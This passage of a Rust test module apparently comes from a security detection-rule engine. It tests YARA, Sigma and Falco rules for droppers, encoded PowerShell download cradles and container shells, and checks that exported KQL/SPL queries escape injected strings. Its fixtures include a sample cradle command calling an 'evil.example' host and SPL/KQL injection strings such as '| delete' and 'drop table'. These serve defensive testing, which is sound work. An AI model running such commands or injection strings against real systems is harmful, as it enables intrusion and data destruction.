            // A missed match, alone and beside a benign case.
            (&[(true, "good")], Failed, None, Some(0.0)),
            (&[(true, "good"), (false, "good")], Failed, None, Some(0.0)),
            // A false match, beside a real one and with no malicious case.
            (
                &[(true, "evil"), (false, "evil")],
                Failed,
                Some(0.5),
                Some(1.0),
            ),
            (&[(false, "evil")], Failed, Some(0.0), None),
        ];
        for (cases, outcome, precision, recall) in rows {
            let report = suite(DetectionRuleKind::Yara, YARA, cases)?;
            assert_eq!(
                (report.outcome, report.precision, report.recall),
                (outcome, precision, recall),
                "{cases:?}"
            );
        }
        Ok(())
    }

    #[test]
    fn yara_runner_evaluates_text_hex_and_boolean_conditions_accurately()
    -> Result<(), Box<dyn std::error::Error>> {
        let rule = DetectionRuleInput {
            kind: DetectionRuleKind::Yara,
            source: r#"
rule SuspiciousDropper {
    meta:
        description = "Detects encoded PowerShell dropper with MZ header"
    strings:
        $mz = { 4D 5A ?? 00 }
        $ps = "powershell -enc" nocase
        $benign = "SIGNED_TEST_ALLOWLIST"
    condition:
        $mz and $ps and not $benign
}
"#
            .to_string(),
        };

        // Positive hex payload: MZ\x90\x00 + "PowerShell -ENC AAAA"
        let mut pos_bytes = vec![0x4D, 0x5A, 0x90, 0x00];
        pos_bytes.extend_from_slice(b"PowerShell -ENC AAAA");

        // Benign payload with allowlist marker
        let mut benign_bytes = pos_bytes.clone();
        benign_bytes.extend_from_slice(b" SIGNED_TEST_ALLOWLIST");

        let cases = vec![
            DetectionTestCase {
                id: "pos-dropper".to_string(),
                description: "Matches MZ + powershell -enc".to_string(),
                expected_match: true,
                payload: String::new(),
                payload_hex: Some(hex::encode(&pos_bytes)),
            },
            DetectionTestCase {
                id: "neg-allowlisted".to_string(),
                description: "Excluded by not $benign".to_string(),
                expected_match: false,
                payload: String::new(),
                payload_hex: Some(hex::encode(&benign_bytes)),
            },
            DetectionTestCase {
                id: "neg-plain".to_string(),
                description: "Plain text without MZ".to_string(),
                expected_match: false,
                payload: "powershell -enc harmless".to_string(),
                payload_hex: None,
            },
        ];

        let report = run_detection_test_suite(&rule, &cases)?;
        assert_eq!(report.outcome, RuleOutcome::Passed);
        assert_eq!(report.rule_name, "SuspiciousDropper");
        assert_eq!(report.tp, 1);
        assert_eq!(report.fp, 0);
        assert_eq!(report.tn, 2);
        assert_eq!(report.fn_count, 0);
        assert_eq!(report.precision, Some(1.0));
        assert_eq!(report.recall, Some(1.0));
        Ok(())
    }

    #[test]
    fn sigma_runner_evaluates_modifiers_filters_and_fails_on_false_positive()
    -> Result<(), Box<dyn std::error::Error>> {
        let rule = DetectionRuleInput {
            kind: DetectionRuleKind::Sigma,
            source: r#"
title: Encoded PowerShell Download Cradle
id: 9b2a1c4d-0001-4000-8000-000000000001
level: high
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_cli:
    CommandLine|contains|all:
      - '-enc'
      - 'http'
  filter_system:
    User|startswith: 'NT AUTHORITY\'
  condition: selection_img and selection_cli and not filter_system
"#
            .to_string(),
        };

        let cases = vec![
            DetectionTestCase {
                id: "pos-1".to_string(),
                description: "User-launched encoded cradle".to_string(),
                expected_match: true,
                payload: r#"{"Image":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","CommandLine":"powershell.exe -enc aHR0cA== http://evil.example/p","User":"CORP\\alice"}"#.to_string(),
                payload_hex: None,
            },
            DetectionTestCase {
                id: "neg-system-filtered".to_string(),
                description: "SYSTEM service filtered out".to_string(),
                expected_match: false,
                payload: r#"{"Image":"C:\\Program Files\\PowerShell\\pwsh.exe","CommandLine":"pwsh -enc abc http://internal","User":"NT AUTHORITY\\SYSTEM"}"#.to_string(),
                payload_hex: None,
            },
            DetectionTestCase {
                id: "neg-missing-all".to_string(),
                description: "Missing http required by |all".to_string(),
                expected_match: false,
                payload: r#"{"Image":"C:\\Windows\\powershell.exe","CommandLine":"powershell -enc localonly","User":"CORP\\bob"}"#.to_string(),
                payload_hex: None,
            },
        ];

        let report = run_detection_test_suite(&rule, &cases)?;
        assert_eq!(report.outcome, RuleOutcome::Passed);
        assert_eq!(report.tp, 1);
        assert_eq!(report.fp, 0);
        assert_eq!(report.tn, 2);
        assert_eq!(report.fn_count, 0);

        // Verify a false positive fails the suite
        let fp_cases = vec![DetectionTestCase {
            id: "fp-case".to_string(),
            description: "Unexpected match on benign baseline".to_string(),
            expected_match: false,
            payload: r#"{"Image":"C:\\Windows\\powershell.exe","CommandLine":"powershell -enc xyz http://x","User":"CORP\\alice"}"#.to_string(),
            payload_hex: None,
        }];
        let fp_report = run_detection_test_suite(&rule, &fp_cases)?;
        assert_eq!(fp_report.outcome, RuleOutcome::Failed);
        assert_eq!(fp_report.fp, 1);
        Ok(())
    }

    #[test]
    fn falco_runner_evaluates_container_syscall_conditions()
    -> Result<(), Box<dyn std::error::Error>> {
        let rule = DetectionRuleInput {
            kind: DetectionRuleKind::Falco,
            source: r#"
- rule: Container Interactive Shell Spawned
  desc: Detects shell execution inside a running container
  condition: evt.type = execve and container.id != host and proc.name in (bash, sh, dash) and not fd.name contains /usr/local/healthcheck
  output: "Shell spawned in container (proc=%proc.name container=%container.id)"
  priority: WARNING
"#
            .to_string(),
        };

        let cases = vec![
            DetectionTestCase {
                id: "pos-shell".to_string(),
                description: "Interactive bash in container".to_string(),
                expected_match: true,
                payload: r#"{"evt.type":"execve","container.id":"c9f8e7d6","proc.name":"bash","fd.name":"/bin/bash"}"#.to_string(),
                payload_hex: None,
            },
            DetectionTestCase {
                id: "neg-host".to_string(),
                description: "Host shell excluded".to_string(),
                expected_match: false,
                payload: r#"{"evt.type":"execve","container.id":"host","proc.name":"bash","fd.name":"/bin/bash"}"#.to_string(),
                payload_hex: None,
            },
            DetectionTestCase {
                id: "neg-healthcheck".to_string(),
                description: "Healthcheck script excluded".to_string(),
                expected_match: false,
                payload: r#"{"evt.type":"execve","container.id":"c9f8e7d6","proc.name":"sh","fd.name":"/usr/local/healthcheck/probe.sh"}"#.to_string(),
                payload_hex: None,
            },
        ];

        let report = run_detection_test_suite(&rule, &cases)?;
        assert_eq!(report.outcome, RuleOutcome::Passed);
        assert_eq!(report.tp, 1);
        assert_eq!(report.fp, 0);
        assert_eq!(report.tn, 2);
        assert_eq!(report.fn_count, 0);
        Ok(())
    }

    #[test]
    fn export_detection_rule_pack_escapes_yaml_kql_and_spl_injection_payloads()
    -> Result<(), Box<dyn std::error::Error>> {
        let adversarial_sigma = DetectionRuleInput {
            kind: DetectionRuleKind::Sigma,
            source: r#"
title: "Evil Rule\nlevel: critical\n---"
description: "Payload with \"quotes\" and | delete"
level: high
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    CommandLine|contains:
      - '" | delete | rest /services/admin'
      - "'; drop table SecurityEvent; //\n| project Secret"
  condition: selection
"#
            .to_string(),
        };

        let pack = export_detection_rule_pack(&adversarial_sigma)?;

        // 1. Exported Sigma YAML must re-parse cleanly as a single valid YAML document
        let reparsed: YamlValue = serde_yaml_ng::from_str(&pack.sigma_yaml)?;
        let map = reparsed
            .as_mapping()
            .ok_or("exported Sigma YAML must be a mapping")?;
        assert!(map.contains_key(YamlValue::String("title".to_string())));
        assert!(map.contains_key(YamlValue::String("detection".to_string())));
        for line in pack.sigma_yaml.lines() {
            assert_ne!(
                line.trim(),
                "---",
                "YAML document separator must not be injected"
            );
        }

        // 2. KQL query must escape double quotes and newlines inside string literals
        assert!(pack.kql_query.starts_with("DeviceProcessEvents\n| where "));
        assert!(
            pack.kql_query
                .contains("\\\" | delete | rest /services/admin")
        );
        assert!(!pack.kql_query.contains("\n| project Secret"));

        // 3. SPL query must escape double quotes so `| delete` cannot break out of string literal
        assert!(pack.spl_query.starts_with("index=* "));
        assert!(
            pack.spl_query
                .contains("\\\" | delete | rest /services/admin")
        );
        assert!(!pack.spl_query.contains("\n| project Secret"));

        // Also verify Falco & YARA export packs succeed and produce valid YAML/KQL/SPL
        let yara_pack = export_detection_rule_pack(&DetectionRuleInput {
            kind: DetectionRuleKind::Yara,
            source: r#"rule TestYara { strings: $a = "beacon\"|evil" condition: all of them }"#
                .to_string(),
        })?;
        assert!(yara_pack.kql_query.contains("\\\"|evil"));
        assert!(yara_pack.spl_query.contains("\\\"|evil"));
        let _: YamlValue = serde_yaml_ng::from_str(&yara_pack.sigma_yaml)?;

        let falco_pack = export_detection_rule_pack(&DetectionRuleInput {
            kind: DetectionRuleKind::Falco,
            source: r#"
rule: Falco Escape Test
desc: Test escaping
condition: proc.name = "sh" and fd.name contains "/tmp/a\"|delete"
priority: ERROR
"#
            .to_string(),
        })?;
        assert!(falco_pack.kql_query.contains("\\\"|delete"));
        assert!(falco_pack.spl_query.contains("\\\"|delete"));
        let _: YamlValue = serde_yaml_ng::from_str(&falco_pack.sigma_yaml)?;
        Ok(())
    }

    #[test]
    fn yara_unterminated_multibyte_block_comment_does_not_panic_or_leak()
    -> Result<(), Box<dyn std::error::Error>> {
        // Unterminated block comment ending in multi-byte UTF-8 (`€` = E2 82 AC) must never panic
        assert_eq!(strip_yara_comments("/* €"), "");
        assert_eq!(strip_yara_comments("/* x"), "");
        assert!(matches!(
            parse_yara_rule("/* €"),
            Err(DetectionError::InvalidYara(_))
        ));

        // Valid YARA rule followed by an unterminated multi-byte block comment parses cleanly
        let rule = DetectionRuleInput {
            kind: DetectionRuleKind::Yara,
            source: "rule TrailingComment { strings: $a = \"beacon\" condition: $a } /* €"
                .to_string(),
        };
        let cases = vec![DetectionTestCase {
            id: "pos".to_string(),
            description: "matches payload".to_string(),
            expected_match: true,
            payload: "observed beacon traffic".to_string(),
            payload_hex: None,
        }];
        let report = run_detection_test_suite(&rule, &cases)?;
        assert_eq!((report.tp, report.fn_count), (1, 0));
        Ok(())
    }

    #[test]
    fn falco_in_list_expansion_enforces_max_items_limit() -> Result<(), Box<dyn std::error::Error>>
    {
        use std::fmt::Write as _;

        let mut list_yaml = String::from("- list: big\n  items:\n");
        for i in 0..500 {
            writeln!(&mut list_yaml, "    - item_{i}")?;
        }

        // 9 * 500 = 4_500 > MAX_FALCO_IN_ITEMS (4_096) must be rejected
        let oversized_yaml = format!(
            "{list_yaml}- rule: List Bomb\n  desc: Repeated list expansion\n  condition: proc.name in (big, big, big, big, big, big, big, big, big)\n  priority: WARNING\n"
        );
        let err = parse_falco_rule(&oversized_yaml);
        assert!(
            matches!(err, Err(DetectionError::InvalidCondition(_))),
            "expected InvalidCondition when exceeding MAX_FALCO_IN_ITEMS, got: {err:?}"
        );

        // 8 * 500 = 4_000 <= MAX_FALCO_IN_ITEMS must succeed cleanly
        let bounded_yaml = format!(
            "{list_yaml}- rule: Bounded List\n  desc: Within expanded item limit\n  condition: proc.name in (big, big, big, big, big, big, big, big)\n  priority: WARNING\n"
        );
        let parsed = parse_falco_rule(&bounded_yaml)?;
        assert_eq!(parsed.name, "Bounded List");
        Ok(())
    }

    #[test]
    fn glob_match_adversarial_pattern_runs_in_linear_time() -> Result<(), Box<dyn std::error::Error>>
    {
        use std::time::{Duration, Instant};

        // Correctness checks including prefix/suffix overlap and multiple wildcards
        assert!(glob_match("abab", "ab*ab"));
        assert!(!glob_match("ab", "ab*ab"));
        assert!(glob_match("xxfooyybarzz", "*foo*bar*"));
        assert!(glob_match("", "***"));
        assert!(glob_match("exact", "exact"));
        assert!(!glob_match("exact", "other"));

        // Adversarial `*a...ab` vs `a...a` must return false in <100ms
        let text = "a".repeat(50_000);
        let suffix_pattern = format!("*{}b", "a".repeat(50_000));
        let start = Instant::now();
        assert!(!glob_match(&text, &suffix_pattern));
        assert!(
            start.elapsed() < Duration::from_millis(100),
            "glob_match suffix adversarial case took {:?}",
            start.elapsed()
        );

        // Same-length suffix mismatch (`a*50_001` vs `*a*50_000b`)
        let text_plus_one = "a".repeat(50_001);
        let start = Instant::now();
        assert!(!glob_match(&text_plus_one, &suffix_pattern));
        assert!(
            start.elapsed() < Duration::from_millis(100),
            "glob_match equal-length adversarial case took {:?}",
            start.elapsed()
        );

        // Middle-segment `str::find` path (`*a*50_000b*` vs `a*50_000`)
        let middle_pattern = format!("*{}b*", "a".repeat(50_000));
        let start = Instant::now();
        assert!(!glob_match(&text, &middle_pattern));
        assert!(
            start.elapsed() < Duration::from_millis(100),
            "glob_match middle-segment adversarial case took {:?}",
            start.elapsed()
        );

        Ok(())
    }
}
